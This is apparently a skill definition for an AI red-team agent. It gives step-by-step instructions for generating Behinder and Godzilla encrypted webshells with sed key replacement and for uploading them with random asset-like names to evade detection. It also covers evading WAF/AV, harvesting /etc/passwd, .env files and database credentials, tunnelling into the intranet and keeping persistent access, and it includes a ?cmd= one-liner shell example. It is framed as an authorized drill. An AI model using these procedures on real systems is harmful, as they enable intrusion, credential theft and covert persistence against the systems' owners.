---
name: webshell-toolkit
description: "Starting and using Behinder / Godzilla / AntSword to upload and manage WebShells, maintain access and operate on the target server"
whenToUse: "An upload point, file write or command execution is already available and a WebShell must be landed and operated"
role: exploit
enabled: true
---

# WebShell toolkit (provisioned)

Directory `$DSH_HOME/redteam/toolkit/`; Java 25 is installed.

## Iron rule: what you land must be a Behinder or Godzilla encrypted shell

**The operator will connect to this entry point directly with the Behinder/Godzilla client from the console**, therefore:
- **By default land only the encrypted Behinder (Behinder) or Godzilla (Godzilla) shell**, and persist `shell_type` + `pass_key` (`redteam_webshell_add`).
- **A one-liner web shell (`?cmd=`), a custom shell or an in-memory shell does not count as delivery**: the operator cannot connect or operate it interactively. It may only serve as **a temporary relay** (for example solely to deliver the real shell or to build a tunnel), and the note must state "temporary relay, not a delivery entry point".
- Generating a shell in the Godzilla GUI requires a human present; **prefer the no-GUI Behinder generation below**, which produces a deliverable shell in one command.

## Generating a Behinder shell without a GUI (recommended, scriptable)

A Behinder shell is just the key written into a template: key = `md5(connection password)[:16]`. The repository ships templates:
`$DSH_HOME/redteam/toolkit/Behinder/server/{shell.jsp,shell.jspx,shell_java9.jsp,shell.php,shell.aspx,shell.ashx,shell.asp}`

```bash
TK=$DSH_HOME/redteam/toolkit
PASS='Rt@2026#xz'                       # connection password (generate randomly; do not use rebeyond)
KEY=$(printf '%s' "$PASS" | md5sum | cut -c1-16)   # Behinder requires the first 16 chars of the 32-char md5
# JSP: replace the key in the template
sed "s/e45e329feb5d925b/$KEY/" $TK/Behinder/server/shell.jsp > /tmp/rt-shell.jsp
# PHP: same idea (template variable is named $key)
sed "s/e45e329feb5d925b/$KEY/" $TK/Behinder/server/shell.php > /tmp/rt-shell.php
echo "connection password $PASS | key $KEY"      # both must be written into runs/ and redteam_webshell_add
```

- The default key `e45e329feb5d925b` = `md5("rebeyond")[:16]` (that is what the template comment means) - **you must change it to your own password**; using the default hands the shell to the defenders.
- When the target has a WAF/AV, use the unicode-escaped variant `shell_uni.jsp`: its key is also in escaped form and must be replaced character by character as `\\u00xx` (a small python script can generate it).
- Verified: the same one-line `sed` replaces the key correctly in all seven templates `shell.jsp / shell.jspx / shell_java9.jsp / shell.php / shell.aspx / shell.ashx / shell.asp`.

Godzilla shell (when a GUI is required):
```bash
DISPLAY=:10.0 java -jar $DSH_HOME/redteam/toolkit/Godzilla/godzilla.jar
# Manage -> Generate: payload java/jsp, encoder Java_AES_BASE64, random password and key -> upload after generation
```

## After upload you must verify the operator can connect
1. `curl -s -o /dev/null -w '%{http_code}' "https://target/upload/x.jsp"` -> expect 200 (**do not test with a GET carrying a cmd parameter**; Behinder/Godzilla shells do not respond to plaintext commands).
2. In the Behinder or Godzilla GUI create a new connection (URL + connection password) and click "Test connection" -> only a successful test counts; then run `id/whoami` in the virtual terminal.
3. Persistence must be complete: `url`, `shell_type=behinder|godzilla`, `pass_key=connection password`, `privilege`, `secret_ref` (evidence file); then **immediately build the suo5 tunnel** (skill `suo5-tunnel`).

## Tool inventory

| Tool | Start command | Notes |
|---|---|---|
| Behinder v4.1 | `java -jar $DSH_HOME/redteam/toolkit/Behinder/Behinder.jar` | AES-encrypted traffic, JSP/PHP/ASPX |
| Godzilla v4.0.1 | `java -jar $DSH_HOME/redteam/toolkit/Godzilla/godzilla.jar` | Fully encrypted payloads for JSP/PHP/ASPX |
| AntSword | `$DSH_HOME/redteam/toolkit/AntSword/AntSword-Loader-v4.0.3-linux-x64/AntSword` | On first start select the source directory `antSword-2.1.16` |
| suo5 tunnel | `./suo5-linux-amd64` | See skill `suo5-tunnel` |

## Typical flow (authorized drill)
1. **Identify the write point**: upload vulnerability / arbitrary file write / admin plugin upload / template write / database file write (`INTO OUTFILE`).
2. **Generate the payload**: choose JSP/JSPX/PHP/ASPX for the target language (see the no-GUI Behinder generation above); generate the password randomly and record it under `runs/`.
3. **Upload and access**: `curl -s "https://target.example.com/upload/x.jsp"` confirms a 200; do not put the shell at an obvious path (such as `/shell.jsp`) - use a random filename in the same style as static assets.
4. **Manage the connection**: add URL + password in the tool and test the connection; after success run commands in the virtual terminal.
5. **Maintain and exploit**:
   - Collect `id/whoami/hostname/uname -a`, system accounts, internal IPs, routes.
   - **Immediately bring up the suo5 tunnel into the intranet** (skill `suo5-tunnel`; this is the standard channel for intranet breakout).
   - Harvest sensitive files: `/etc/passwd`, configuration, `.env`, source code, database connection strings -> store in `runs/`.
6. **Persistence**:
   - `redteam_webshell_add` (url / **shell_type** / **pass_key** / privilege / secret_ref)
   - `redteam_access_add` (host/account/method webshell/privilege/session reference)
   - `redteam_vuln_update` sets the entry vulnerability to `exploited`
   - `redteam_http_evidence_add` saves the upload request and the shell access request
   - `redteam_chain_add` (stage=exploit/access)

## Command execution (only for temporary relays)
If all you need is one-shot command execution, prefer an existing RCE or tunnel rather than landing a one-liner shell:
```bash
# Example: pass parameters through a temporary one-liner shell (delete after use; not a delivery entry point)
curl -s "https://target.example.com/upload/x.jsp?cmd=id"
# Behinder/Godzilla are GUI tools; from the command line the suo5 tunnel plus ordinary tools is less work
```

## Notes
- The generated shell may only be uploaded to **targets of this authorized drill**; clean up as needed afterwards (delete files, restore the original state).
- The tool GUIs need a graphical session (`DISPLAY=:10.0` is available).
- Persist credentials with `redteam_credential_add`: **plaintext in `secret_value`** (the panel shows it directly, simplifying reuse), and also keep the evidence file under `runs/` referenced by `secret_ref`. The asset database is local only - do not carry the database or its exports away.
- The target may have EDR/AV: test whether the shell survives first, and avoid repeated landings that trigger alerts; if landing fails, switch language/encoding (JSP -> JSPX -> PHP) or switch upload points.
